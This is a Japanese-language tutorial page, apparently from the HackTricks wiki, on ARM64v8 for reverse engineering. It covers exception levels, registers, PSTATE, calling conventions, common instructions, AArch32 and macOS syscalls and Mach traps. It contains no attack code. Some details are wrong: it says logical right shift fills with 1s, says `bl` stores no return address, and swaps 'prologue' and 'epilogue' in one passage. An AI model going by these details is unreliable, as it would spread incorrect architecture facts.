# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>ARM64v8の概要

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**例外レベル（EL）（ARM64v8）**

Armv8アーキテクチャでは、例外レベル（EL）が特権レベルと実行環境を定義します。アーキテクチャではEL0からEL3までの4つのレベルが定義されていますが、特定のシステムが一般的な例で説明されているとおりにすべてのレベルを使うとは限りません。<sup>[[5]](#references)</sup>

1. **EL0 - ユーザーモード**:
   - これは最も特権の低いレベルで、通常のアプリケーションコードの実行に使用されます。
   - EL0で実行されるアプリケーションは、互いに、またシステムソフトウェアから隔離されており、セキュリティと安定性が向上します。
2. **EL1 - オペレーティングシステムのカーネルモード**:
   - ほとんどのオペレーティングシステムのカーネルは、このレベルで実行されます。
   - EL1はEL0よりも多くの特権を持ち、システムリソースにアクセスできますが、システムの完全性を確保するため、いくつかの制限があります。EL0からEL1への移行にはSVC命令を使用します。
3. **EL2 - ハイパーバイザーモード**:
   - このレベルは仮想化に使用されます。EL2で実行されるハイパーバイザーは、同じ物理ハードウェア上で動作する複数のオペレーティングシステム（それぞれが独自のEL1で動作）を管理できます。
   - EL2は、仮想化環境の隔離と制御のための機能を提供します。
   - そのため、Parallelsなどの仮想マシンアプリケーションは、`hypervisor.framework`を使用してEL2とやり取りし、カーネル拡張機能を必要とせずに仮想マシンを実行できます。
   - EL1からEL2への移行には`HVC`命令を使用します。
4. **EL3 - セキュアモニターモード**:
   - これは最も特権の高いレベルで、セキュアブートや信頼できる実行環境によく使用されます。
   - EL3は、セキュア状態と非セキュア状態間のアクセス（セキュアブート、信頼できるOSなど）を管理・制御できます。
   - このインターフェイスが実装されている場合、ソフトウェアは`SMC`（Secure Monitor Call）命令を使ってセキュアモニターへの移行を要求します。
   - 以前のAppleのセキュリティ関連資料では、**Kernel Patch Protection（KPP）** が特権的なモニターレベルでの強制措置とともに論じられることがよくありました。これは歴史的背景としては有用ですが、AppleがEL3を使用しなくなった、あるいはすべてのAppleプラットフォームがEL3でKPPを実装しているという一律の主張は、世代を超えて当てはまるものではありません。現在のAppleのドキュメントでは、Kernel Integrity Protection、System Coprocessor Integrity Protection、SPTM、TXMなどの保護機能が説明されています。分析対象のSoCとOSのバージョンを確認してください。<sup>[[6]](#references)</sup>

これらのレベルを利用することで、ユーザーアプリケーションから最も特権の高いシステムソフトウェアまで、システムのさまざまな要素を構造的かつ安全に管理できます。ARMv8の特権レベルの仕組みにより、さまざまなシステムコンポーネントを効果的に隔離でき、システムのセキュリティと堅牢性が向上します。

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**レジスタ（ARM64v8）**

ARM64には**汎用レジスタが31個**あり、`x0`から`x30`までのラベルが付いています。それぞれに**64ビット**（8バイト）の値を格納できます。32ビット演算では、同じレジスタを`w0`から`w30`として参照します。<sup>[[5]](#references)</sup>

1. **`x0`** から **`x7`** - 通常、スクラッチレジスタやサブルーチンへの引数渡しに使用されます。
   - **`x0`** には、関数の戻り値も格納されます。
2. **`x8`** - Linuxカーネルでは、`x8`は`svc`命令のシステムコール番号として使用されます。**macOSではx16が使用されます!**
3. **`x9`** から **`x15`** - その他の一時レジスタで、ローカル変数によく使用されます。
4. **`x16`** と **`x17`** - **プロシージャ内呼び出しレジスタ**。即値を扱う一時レジスタです。間接関数呼び出しやPLT（プロシージャ・リンケージ・テーブル）のスタブにも使用されます。
   - **`x16`** は、**macOS**で **`svc`** 命令の**システムコール番号**として使用されます。
5. **`x18`** - **プラットフォームレジスタ**。汎用レジスタとして使用できますが、一部のプラットフォームでは、プラットフォーム固有の用途のために予約されています。たとえば、Windowsでは現在のスレッド環境ブロックへのポインターとして、Linuxカーネルでは現在**実行中のタスク構造体**を指すために使用されます。
6. **`x19`** から **`x28`** - これらは呼び出し先保存レジスタです。関数は呼び出し元のためにこれらのレジスタの値を保持する必要があるため、スタックに保存し、呼び出し元に戻る前に復元します。
7. **`x29`** - スタックフレームを追跡するための**フレームポインター**です。関数呼び出しによって新しいスタックフレームが作成されると、**`x29`** レジスタは**スタックに保存**され、**新しい**フレームポインターのアドレスは （**`sp`** のアドレス）は**このレジスタに保存**されます。
   - このレジスタは**汎用レジスタ**としても使用できますが、通常は**ローカル変数**への参照として使用されます。
8. **`x30`** または **`lr`** - **リンクレジスタ**です。`BL`（リンク付き分岐）または`BLR`（レジスタへのリンク付き分岐）命令が実行されると、**戻りアドレス**を保持します。このレジスタに **`pc`** の値を格納することで実行されます。
   - 他のレジスタと同様に使用することもできます。
   - 現在の関数が新しい関数を呼び出し、その結果`lr`を上書きする場合、関数の冒頭でそれをスタックに保存します。これはエピローグです（`stp x29, x30 , [sp, #-48]; mov x29, sp` -> `fp`と`lr`を保存し、領域を確保して新しい`fp`を設定します）。そして最後に復元します。これがプロローグです（`ldp x29, x30, [sp], #48; ret` -> `fp`と`lr`を復元して戻ります）。
9. **`sp`** - **スタックポインター**。スタックの先頭位置を追跡するために使用されます。
   - **`sp`** の値は、常に少なくとも**クワッドワード**の**アラインメント**を保つ必要があります。そうしないと、アラインメント例外が発生する可能性があります。
10. **`pc`** - 次の命令を指す**プログラムカウンター**です。このレジスタは、例外の生成、例外からの復帰、および分岐によってのみ更新できます。このレジスタを読み取れる通常の命令は、リンク付き分岐命令（BL、BLR）だけです。これらの命令は **`pc`** のアドレスを **`lr`**（リンクレジスタ）に格納します。
11. **`xzr`** - **ゼロレジスタ**。**32**ビットレジスタ形式では **`wzr`** とも呼ばれます。ゼロ値を簡単に取得する（よく使われる操作）ため、または **`subs`** を使った比較（例：**`subs XZR, Xn, #10`**）で、結果のデータをどこにも保存しない（**`xzr`** に保存する）ために使用できます。

**`Wn`** レジスタは、**`Xn`** レジスタの**32ビット**版です。

> [!TIP]
> X0～X18レジスタは揮発性で、関数呼び出しや割り込みによって値が変わることがあります。一方、X19～X28レジスタは非揮発性で、関数呼び出しをまたいで値を保持する必要があります（「呼び出された側が保存」）。

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>SIMDおよび浮動小数点レジスタ

さらに、**128ビット長のレジスタが32個**あり、最適化された単一命令複数データ（SIMD）演算や浮動小数点演算に使用できます。これらはVnレジスタと呼ばれますが、**64**ビット、**32**ビット、**16**ビットおよび**8**ビットで動作させることもでき、その場合は **`Qn`**、**`Dn`**、**`Sn`**、**`Hn`**、**`Bn`** と呼ばれます。

### <span class="translation-source-anchor" id="system-registers"></span>システムレジスタ

**数百個あるシステムレジスタ**は、特殊目的レジスタ（SPR）とも呼ばれ、**監視**や**制御**に使用され、**プロセッサ**の動作を管理します。\
これらの読み取りや設定には、専用の特殊命令 **`mrs`** および **`msr`** のみを使用できます。

リバースエンジニアリングでは、特殊レジスタ **`TPIDR_EL0`** および **`TPIDDR_EL0`** がよく見つかります。`EL0`という接尾辞は、そのレジスタにアクセスできる**最小の例外レベル**を示します（この場合、EL0は通常のプログラムが実行される通常の例外（特権）レベルです）。\
これらは、メモリ内のスレッドローカルストレージ領域の**ベースアドレス**を格納するためによく使われます。通常、1つ目はEL0で実行されるプログラムから読み書きできますが、2つ目はEL0から読み取り、EL1（カーネルなど）から書き込むことができます。

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE**にはプロセッサ状態のフィールドが含まれます。例外が発生すると、関連する状態は **`SPSR_ELx`** に保存されます。ここで`x`は例外を処理する例外レベルを示し、復帰時に状態を復元できるようにします。\
アクセス可能なフィールドは次のとおりです。

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- 条件フラグ **`N`**、**`Z`**、**`C`**、**`V`**：
  - **`N`** は、演算結果が負であることを示します
  - **`Z`** は、演算結果がゼロであることを示します
  - **`C`** は、演算で桁上がりが発生したことを示します
  - **`V`** は、演算で符号付きオーバーフローが発生したことを示します：
    - 正の数どうしの和が負の結果になる。
    - 負の数どうしの和が正の結果になる。
    - 減算では、小さな正の数から大きな負の数を引く（またはその逆）と、結果が指定されたビット幅の範囲内で表現できないことがあります。
    - 当然ながら、プロセッサは演算が符号付きかどうかを認識しないため、演算時にCフラグとVフラグを確認し、符号付きか符号なしかに応じてキャリーが発生したかどうかを示します。

> [!WARNING]
> すべての命令がこれらのフラグを更新するわけではありません。**`CMP`** や **`TST`** のように更新する命令もあれば、**`ADDS`** のように末尾にsが付く命令も更新します。

- 現在の**レジスタ幅フラグ（`nRW`）**：このフラグの値が0の場合、プログラムは再開後、AArch64実行状態で動作します。
- 現在の**例外レベル**（**`EL`**）：EL0で実行される通常のプログラムでは、値は0です。
- **シングルステップ**フラグ（**`SS`**）：デバッガーが、例外を通じて **`SPSR_ELx`** 内のSSフラグを1に設定し、シングルステップ実行を行うために使用します。プログラムは1ステップ実行した後、シングルステップ例外を発生させます。
- **不正例外**状態フラグ（**`IL`**）：特権ソフトウェアが無効な例外レベル遷移を行った場合にそれを示すために使用されます。このフラグが1に設定され、プロセッサは不正状態例外を発生させます。
- **`DAIF`** フラグ：特権プログラムは、これらのフラグを使って特定の外部例外を選択的にマスクできます。
  - **`A`** が1の場合、**非同期アボート**が発生します。**`I`** は外部ハードウェアの**割り込み要求**（IRQ）への応答を設定します。また、Fは**高速割り込み要求**（FIR）に関連します。
- **スタックポインター選択**フラグ（**`SPS`**）：EL1以上で動作する特権プログラムは、自身のスタックポインターレジスタとユーザーモデルのスタックポインター（例：`SP_EL1`と`EL0`）を切り替えて使用できます。この切り替えは、特殊レジスタ **`SPSel`** に書き込むことで行います。これはEL0からは実行できません。

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**呼び出し規約（ARM64v8）**

ARM64の呼び出し規約では、関数の**最初の8つの引数**はレジスタ **`x0`から`x7`** に渡します。**残りの**引数は**スタック**に渡します。**戻り値**はレジスタ **`x0`** で返され、**128ビットの場合は** **`x1`** も使用されます。**`x19`** から **`x30`** までのレジスタと **`sp`** レジスタは、関数呼び出しの前後で**保持**する必要があります。

アセンブリで関数を読むときは、**関数のプロローグとエピローグ**を探してください。**プロローグ**では通常、フレームポインター（`x29`）を**保存し**、**新しいフレームポインターを** **設定**し、**スタック領域を確保**します。**エピローグ**では通常、保存したフレームポインターを**復元**し、関数から**戻ります**。

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Swiftの呼び出し規約

Swiftには独自の**呼び出し規約**があり、[**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)で確認できます。

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**一般的な命令（ARM64v8）**

ARM64命令は一般に、**形式 `opcode dst, src1, src2`** を持ち、**`opcode`** は実行する**操作**（`add`、`sub`、`mov`など）であり、**`dst`** は結果が格納される**宛先**レジスタを表し、**`src1`** と **`src2`** は**ソース**レジスタを表します。ソースレジスタの代わりに即値を使用することもできます。

- **`mov`**：値をある**レジスタ**から別のレジスタへ**移動**します。
  - 例：`mov x0, x1` — `x1`の値を`x0`へ移動します。
- **`ldr`**：**メモリ**から**レジスタ**へ値を**読み込み**ます。
  - 例：`ldr x0, [x1]` — `x1`が指すメモリ位置から値を`x0`へ読み込みます。
  - **オフセットモード**：元のポインターに適用するオフセットを指定します。例：
    - `ldr x2, [x1, #8]`：x1 + 8の位置にある値をx2に読み込みます。
    - `ldr x2, [x0, x1, lsl #2]`：配列x0の位置x1（インデックス）\* 4にある要素をx2に読み込みます。
  - **プリインデックスモード**：元のアドレスに計算を適用し、その結果を取得するとともに、新しいアドレスを元のレジスタに格納します。
    - `ldr x2, [x1, #8]!`：`x1 + 8`を`x2`に読み込み、計算結果`x1 + 8`をx1に格納します。
    - `str lr, [sp, #-4]!`：リンクレジスタをspに格納し、レジスタspを更新します。
  - **ポストインデックスモード**：前のモードと同様ですが、まずメモリアドレスにアクセスし、その後でオフセットを計算して格納します。
    - `ldr x0, [x1], #8`：`x1`の値を`x0`に読み込み、`x1 + 8`でx1を更新します。
  - **PC相対アドレッシング**：この場合、読み込むアドレスはPCレジスタを基準に計算されます。
    - `ldr x1, =_start`：`_start`シンボルの開始アドレスを、現在のPCを基準としてx1に読み込みます。
- **`str`**：値を**レジスタ**から**メモリ**へ**格納**します。
  - 例：`str x0, [x1]` — `x0`の値を`x1`が指すメモリ位置に格納します。
- **`ldp`**：**レジスタペアの読み込み**。この命令は、**連続するメモリ**位置から**2つのレジスタを読み込み**ます。メモリアドレスは通常、別のレジスタの値にオフセットを加えて算出されます。
  - 例：`ldp x0, x1, [x2]` — `x0`と`x1`を、それぞれ`x2`と`x2 + 8`のメモリ位置から読み込みます。
- **`stp`**：**レジスタペアの格納**。この命令は、**連続するメモリ**位置に**2つのレジスタを格納**します。メモリアドレスは通常、別のレジスタの値にオフセットを加えて算出されます。
  - 例: `stp x0, x1, [sp]` — これにより、`x0`と`x1`が、それぞれ`sp`と`sp + 8`のメモリ位置に格納されます。
  - `stp x0, x1, [sp, #16]!` — これにより、`x0`と`x1`が、それぞれ`sp+16`と`sp + 24`のメモリ位置に格納され、`sp`が`sp+16`に更新されます。
- **`add`**: **加算** 2つのレジスタの値をレジスタに格納します。
  - 構文: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> 宛先
    - Xn2 -> オペランド1
    - Xn3 | #imm -> オペランド2（レジスタまたは即値）
    - \[shift #N | RRX] -> シフトを実行するか、RRXを呼び出します
  - 例: `add x0, x1, x2` — `x1`と`x2`の値を加算し、その結果を`x0`に格納します。
  - `add x5, x5, #1, lsl #12` — これは4096（1を12回シフトした値）に相当します -> 1 0000 0000 0000 0000
  - **`adds`** `add`を実行し、フラグを更新します
- **`sub`**: 2つのレジスタの値を**減算**し、その結果をレジスタに格納します。
  - **`add`** の**構文**を確認してください。
  - 例: `sub x0, x1, x2` — `x1`から`x2`の値を減算し、その結果を`x0`に格納します。
  - **`subs`** subと同様ですが、フラグも更新します
- **`mul`**: **2つのレジスタ**の値を**乗算**し、その結果をレジスタに格納します。
  - 例: `mul x0, x1, x2` — `x1`と`x2`の値を乗算し、その結果を`x0`に格納します。
- **`div`**: あるレジスタの値を別のレジスタの値で**除算**し、その結果をレジスタに格納します。
  - 例: `div x0, x1, x2` — `x1`の値を`x2`で除算し、その結果を`x0`に格納します。
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **論理左シフト**: 末尾に0を追加して他のビットを前方へ移動します（2のn乗を掛ける）。
  - **論理右シフト**: 先頭に1を追加して他のビットを後方へ移動します（符号なし数値を2のn乗で割る）。
  - **算術右シフト**: **`lsr`** と同様ですが、最上位ビットが1の場合に0ではなく**1を追加します**（符号付き数値を2のn乗で割る）。
  - **右ローテート**: **`lsr`** と同様ですが、右側から取り除かれたビットを左側に追加します。
  - **拡張付き右ローテート**: **`ror`** と同様ですが、キャリーフラグを「最上位ビット」として扱います。そのため、キャリーフラグがビット31に移動し、取り除かれたビットがキャリーフラグに移動します。
- **`bfm`**: **ビットフィールド移動**。これらの命令は、値から**ビット`0...n`をコピーし** 値のビットを位置 **`m..m+n`** に配置します。**`#s`** は**最左ビット**の位置を指定し、**`#r`** は**右ローテート量**を指定します。
  - ビットフィールド移動: `BFM Xd, Xn, #r`
  - 符号付きビットフィールド移動: `SBFM Xd, Xn, #r, #s`
  - 符号なしビットフィールド移動: `UBFM Xd, Xn, #r, #s`
- **ビットフィールドの抽出と挿入:** レジスタからビットフィールドをコピーし、別のレジスタにコピーします。
  - **`BFI X1, X2, #3, #4`** X2から4ビットを、X1の3ビット目から挿入します
  - **`BFXIL X1, X2, #3, #4`** X2の3ビット目から4ビットを抽出し、X1にコピーします
  - **`SBFIZ X1, X2, #3, #4`** X2の4ビットを符号拡張し、ビット位置3からX1に挿入します。右側のビットはゼロにします
  - **`SBFX X1, X2, #3, #4`** X2のビット3から始まる4ビットを抽出して符号拡張し、その結果をX1に格納します
  - **`UBFIZ X1, X2, #3, #4`** X2の4ビットをゼロ拡張し、ビット位置3からX1に挿入します。右側のビットはゼロにします
  - **`UBFX X1, X2, #3, #4`** X2のビット3から始まる4ビットを抽出し、ゼロ拡張した結果をX1に格納します。
- **Xへの符号拡張:** 値の符号を拡張します（符号なしの場合は単に0を追加します）。これにより、その値を使った演算が可能になります:
  - **`SXTB X1, W2`** バイト値の符号を**W2からX1へ**拡張し（`W2`は`X2`の半分）、64ビット幅にします
  - **`SXTH X1, W2`** 16ビット値の符号を**W2からX1へ**拡張し、64ビット幅にします
  - **`SXTW X1, W2`** バイト値の符号を**W2からX1へ**拡張し、64ビット幅にします
  - **`UXTB X1, W2`** バイト値に0を追加して（符号なし）、**W2からX1へ** 64ビット幅にします
- **`extr`:** 指定した**連結されたレジスタのペア**からビットを抽出します。
  - 例: `EXTR W3, W2, W1, #3` これは**W1+W2を連結**し、**W2のビット3からW1のビット3まで**を取り出してW3に格納します。
- **`cmp`**: 2つのレジスタを**比較**し、条件フラグを設定します。これは宛先レジスタをゼロレジスタに設定する **`subs`の別名**です。`m == n`かどうかを調べるのに便利です。
  - **`subs`と同じ構文**をサポートします
  - 例: `cmp x0, x1` — `x0`と`x1`の値を比較し、それに応じて条件フラグを設定します。
- **`cmn`**：**負のオペランドを比較します**。これは **`adds`のエイリアス**で、同じ構文をサポートします。`m == -n`の場合に便利です。
- **`ccmp`**：条件付き比較です。前の比較が真の場合にのみ実行され、nzcvビットを設定します。
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> x1 != x2 かつ x3 < x4 の場合、funcへジャンプ
    - これは、**`ccmp`** が**直前の`cmp`が`NE`だった場合にのみ**実行されるためです。そうでない場合、ビット`nzcv`は0に設定されます（その場合、`blt`の比較条件は満たされません）。
    - これは`ccmn`としても使えます（`cmp`と`cmn`の違いと同様に、負の値を扱います）。
- **`tst`**：比較対象の値のいずれかで、両方のビットが1かどうかを確認します（結果をどこにも保存しないAND演算のように動作します）。レジスタと値を照合し、その値で指定されたレジスタのビットのいずれかが1かどうかを調べるのに便利です。
  - 例：`tst X1, #7` X1の下位3ビットのいずれかが1かどうかを確認します
- **`teq`**：結果を破棄するXOR演算
- **`b`**：無条件分岐
  - 例：`b myFunction`
  - この命令はリンクレジスタに戻りアドレスを格納しないため、呼び出し元に戻る必要があるサブルーチンの呼び出しには適していません。
- **`bl`**：リンク付き**分岐**で、**サブルーチン**を**呼び出す**ために使います。**戻りアドレスを`x30`に格納します**。
  - 例：`bl myFunction` — 関数`myFunction`を呼び出し、戻りアドレスを`x30`に格納します。
  - この命令はリンクレジスタに戻りアドレスを格納しないため、呼び出し元に戻る必要があるサブルーチンの呼び出しには適していません。
- **`blr`**：レジスタへのリンク付き**分岐**で、**サブルーチン**を**呼び出す**ために使われ、ターゲットが**指定**される **レジスタ**です。戻りアドレスを`x30`に格納します（これは
  - 例：`blr x1` — `x1`に格納されたアドレスの関数を呼び出し、戻りアドレスを`x30`に格納します。
- **`ret`**：通常は **`x30`** のアドレスを使って、**サブルーチン**から**戻ります**。
  - 例：`ret` — `x30`の戻りアドレスを使って、現在のサブルーチンから戻ります。
- **`b.<cond>`**：条件付き分岐
  - **`b.eq`**：直前の`cmp`命令に基づき、**等しい場合に分岐**します。
    - 例：`b.eq label` — 直前の`cmp`命令で2つの値が等しいと判定された場合、`label`へジャンプします。
  - **`b.ne`**：**等しくない場合に分岐**します。この命令は条件フラグ（直前の比較命令によって設定されます）を確認し、比較した値が等しくなければ、ラベルまたはアドレスへ分岐します。
    - 例：`cmp x0, x1`命令の後に`b.ne label`を実行すると、`x0`と`x1`の値が等しくない場合、`label`へジャンプします。
- **`cbz`**: **ゼロと比較して分岐**。この命令はレジスタの値をゼロと比較し、一致する場合はラベルまたはアドレスへ分岐します。
  - 例: `cbz x0, label` — `x0` の値がゼロの場合、`label`へジャンプします。
- **`cbnz`**: **ゼロ以外と比較して分岐**。この命令はレジスタの値をゼロと比較し、一致しない場合はラベルまたはアドレスへ分岐します。
  - 例: `cbnz x0, label` — `x0` の値がゼロ以外の場合、`label`へジャンプします。
- **`tbnz`**: ビットをテストし、ゼロ以外の場合に分岐
  - 例: `tbnz x0, #8, label`
- **`tbz`**: ビットをテストし、ゼロの場合に分岐
  - 例: `tbz x0, #8, label`
- **条件付き選択演算**: 条件フラグに応じて動作が変わる演算です。
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> 条件が真なら X0 = X1、偽なら X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> 条件が真なら Xd = Xn、偽なら Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> 条件が真なら Xd = Xn + 1、偽なら Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> 条件が真なら Xd = Xn、偽なら Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> 条件が真なら Xd = NOT(Xn)、偽なら Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> 条件が真なら Xd = Xn、偽なら Xd = - Xm
  - `cneg Xd, Xn, cond` -> 条件が真なら Xd = - Xn、偽なら Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> 条件が真なら Xd = 1、偽なら Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> 条件が真なら Xd = \<すべて1、偽なら Xd = 0
- **`adrp`**: **シンボルのページアドレス**を計算し、レジスタに格納します。
  - 例: `adrp x0, symbol` — `symbol`のページアドレスを計算し、`x0`に格納します。
- **`ldrsw`**: メモリから符号付き**32ビット**値を**ロード**し、**符号拡張して64**ビットにします。一般的なSWITCHのケースで使用されます。
  - 例: `ldrsw x0, [x1]` — `x1`が指すメモリ位置から符号付き32ビット値をロードし、64ビットに符号拡張して、`x0`に格納します。
- **`stur`**: 別のレジスタからのオフセットを使って、**レジスタの値をメモリ位置に格納**します。
  - 例: `stur x0, [x1, #4]` — `x0`の値を、`x1`に現在格納されているアドレスより4バイト先のメモリアドレスに格納します。
- **`svc`**：**システムコール**を実行します。「Supervisor Call」の略です。この命令をプロセッサが実行すると、**ユーザーモードからカーネルモードに切り替わり**、**カーネルのシステムコール処理**コードがあるメモリ内の特定の位置にジャンプします。

  - Example:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**関数プロローグ**

1. **リンクレジスタとフレームポインタをスタックに保存する**：

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **新しいフレームポインタを設定する**：`mov x29, sp`（現在の関数の新しいフレームポインタを設定します）
3. **ローカル変数用の領域をスタック上に確保する**（必要な場合）：`sub sp, sp, <size>`（`<size>`は必要なバイト数）

### <span class="translation-source-anchor" id="function-epilogue"></span>**関数エピローグ**

1. **ローカル変数を解放する（確保していた場合）**：`add sp, sp, <size>`
2. **リンクレジスタとフレームポインタを復元する**：

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **戻る**：`ret`（リンクレジスタ内のアドレスを使用して呼び出し元に制御を戻します）

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>ARMの一般的なメモリ保護

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>AARCH32実行状態

Armv8-Aは32ビットプログラムの実行をサポートします。**AArch32**は**2つの命令セット**のいずれかで実行できます：**`A32`** と **`T32`**。また、**`interworking`** によって両者を切り替えられます。\
**特権モードの** 64ビットプログラムは、例外レベルを下げて特権レベルの低い32ビットへ移行することで、**32ビットプログラムの実行**をスケジュールできます。\
64ビットから32ビットへの移行は、例外レベルを下げることで行われる点に注意してください（たとえば、EL1の64ビットプログラムがEL0のプログラムを起動する場合）。これは、`AArch32`プロセススレッドが実行可能になると、特殊レジスタ **`SPSR_ELx`** の**ビット4**を**1に**設定し、残りの `SPSR_ELx`には **`AArch32`** プログラムのCPSRが格納されます。次に、特権プロセスが **`ERET`** 命令を呼び出すと、プロセッサは **`AArch32`** に移行し、CPSRに応じてA32またはT32に入ります。

**`interworking`** はCPSRのJビットとTビットを使用して行われます。`J=0`かつ`T=0`は **`A32`** を意味し、`J=0`かつ`T=1`は**T32**を意味します。これは基本的に、命令セットがT32であることを示すために**最下位ビットを1に設定する**ことを意味します。\
これは**インターワーキング分岐命令**で設定されますが、PCを宛先レジスタとして設定する他の命令で直接設定することもできます。例：

別の例：

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>レジスタ

32ビットレジスタが16個（r0～r15）あります。**r0からr14**は**あらゆる操作**に使用できますが、通常は一部のレジスタが次の用途に予約されています。

- **`r15`**：プログラムカウンタ（常時）。次の命令のアドレスを格納します。A32では現在のアドレス + 8、T32では現在のアドレス + 4です。
- **`r11`**：フレームポインタ
- **`r12`**：プロシージャ内呼び出し用レジスタ
- **`r13`**：スタックポインタ（スタックは常に16バイト境界にアラインされます）
- **`r14`**：リンクレジスタ

さらに、レジスタは **`banked registries`** にバックアップされています。これはレジスタの値を保存する場所で、例外処理や特権操作時に**高速なコンテキスト切り替え**を可能にし、その都度レジスタを手動で保存・復元する必要をなくします。\
これは、例外が発生した際に、プロセッサの状態を **`CPSR`から、例外を受け取るプロセッサモードの`SPSR`に保存する**ことで実現されます。例外から復帰するときは、**`CPSR`** が **`SPSR`** から復元されます。

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - 現在のプログラムステータスレジスタ

AArch32のCPSRは、AArch64の **`PSTATE`** と同様に機能し、例外発生時には後で実行を再開できるよう **`SPSR_ELx`** にも保存されます。

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

フィールドはいくつかのグループに分かれています。

- アプリケーションプログラムステータスレジスタ（APSR）：算術フラグ。EL0からアクセス可能
- 実行状態レジスタ：プロセスの動作（OSによって管理）。

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>アプリケーションプログラムステータスレジスタ（APSR）

- **`N`**、**`Z`**、**`C`**、**`V`** フラグ（AArch64と同様）
- **`Q`** フラグ：専用の飽和算術命令の実行中に**整数の飽和が発生すると**、1に設定されます。いったん **`1`** に設定されると、手動で0に設定されるまでその値を保持します。また、その値を暗黙的に確認する命令はないため、手動で読み取る必要があります。
- **`GE`**（以上）フラグ：SIMD（単一命令・複数データ）演算、たとえば「並列加算」や「並列減算」で使用されます。これらの演算では、1つの命令で複数のデータ要素を処理できます。

  たとえば、**`UADD8`** 命令は、（2つの32ビットオペランドから）4組のバイトを**並列に加算し**、結果を32ビットレジスタに格納します。その後、結果に基づいて **`APSR`の`GE`フラグを設定します**。各GEフラグはバイト加算のいずれかに対応し、そのバイトペアの加算で**オーバーフローが発生したか**を示します。

  **`SEL`** 命令は、これらのGEフラグを使って条件付きの処理を実行します。

#### <span class="translation-source-anchor" id="execution-state-registers"></span>実行状態レジスタ

- **`J`** ビットと **`T`** ビット：**`J`** は0である必要があり、**`T`** が0の場合は 命令セットA32が使用され、1の場合はT32が使用されます。
- **ITブロック状態レジスタ**（`ITSTATE`）：これらはビット10～15および25～26です。**`IT`** を先頭に付けた命令グループ内の命令に対する条件を格納します。
- **`E`** ビット：**エンディアン**を示します。
- **モードおよび例外マスクビット**（0～4）：現在の実行状態を決定します。**5番目**は、プログラムが32ビット（1）と64ビット（0）のどちらで実行されているかを示します。残りの4ビットは、**現在使用中の例外モード**（例外が発生し、その処理中である状態）を表します。設定された値は、この例外の処理中に別の例外が発生した場合の**現在の優先度を示します**。

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**：**`A`**、`I`、`F`ビットを使って、一部の例外を無効にできます。**`A`** が1の場合、**非同期アボート**が発生することを意味します。**`I`** は外部ハードウェアの**割り込み要求**（IRQ）への応答を設定します。Fは**高速割り込み要求**（FIR）に関連します。

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>BSDシステムコール

[**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)を確認するか、`cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h`を実行してください。BSDシステムコールでは**x16 > 0**となります。

### <span class="translation-source-anchor" id="mach-traps"></span>Machトラップ

[**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html)の`mach_trap_table`と、[**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h)のプロトタイプを確認してください。Machトラップの最大数は`MACH_TRAP_TABLE_COUNT` = 128です。Machトラップでは**x16 < 0**となるため、前の一覧にある番号の前に**マイナス**を付けて呼び出す必要があります。**`_kernelrpc_mach_vm_allocate_trap`** は **`-10`** です。

これらの（およびBSDの）システムコールの呼び出し方を調べるには、逆アセンブラで **`libsystem_kernel.dylib`** を確認することもできます。

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

また、**Ida**や**Ghidra**では、キャッシュを渡すだけで、キャッシュから**特定のdylib**を逆コンパイルすることもできます。

> [!TIP]
